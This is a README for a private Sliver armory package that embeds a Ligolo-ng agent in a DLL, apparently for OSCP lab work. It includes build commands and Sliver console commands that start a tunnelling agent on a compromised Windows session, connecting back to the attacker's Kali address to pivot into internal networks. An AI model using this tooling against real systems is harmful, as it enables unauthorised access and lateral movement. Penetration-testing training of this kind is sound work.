# Private Ligolo Armory

This is a private, signed Sliver Armory catalog for the Windows x64 Ligolo agent. It uses Sliver's normal `armory add` and `armory install` commands. The package and index are signed with Minisign. The signing key stays outside this workspace at `~/.config/oscp-ligolo-armory/minisign.key`.

## Build and serve on Kali

From this directory:

```sh
python3 build_armory.py --agent /path/to/windows/agent.exe
python3 -m http.server 18376 --bind 127.0.0.1 --directory dist
```

The build prints the public key. Keep the HTTP server running while installing or updating. The build embeds the supplied agent in `ligolo.dll` and writes the signed package and index to `dist/`. In the OSCP workspace, `--agent` may be omitted because it defaults to `tools/ligolo-ng-0.9.2/agent.exe`.

## Install in the Sliver console

```text
armory add oscp-ligolo --url http://127.0.0.1:18376/index.json --pubkey <PUBLIC_KEY>
armory install ligolo-start --armory oscp-ligolo
extensions
```

The catalog contains one package that provides `ligolo-start`, `ligolo-status`, and `ligolo-stop`. After selecting a Windows x64 session:

```text
use <SESSION_ID>
ligolo-start <KALI_VPN_IP>:11601
ligolo-status
ligolo-stop
```

The selected implant starts a separate Windows Ligolo agent process. Run the Ligolo proxy and manage tunnels from Kali. Rebuild and use `armory install ligolo-start --armory oscp-ligolo --force` to update the extension.
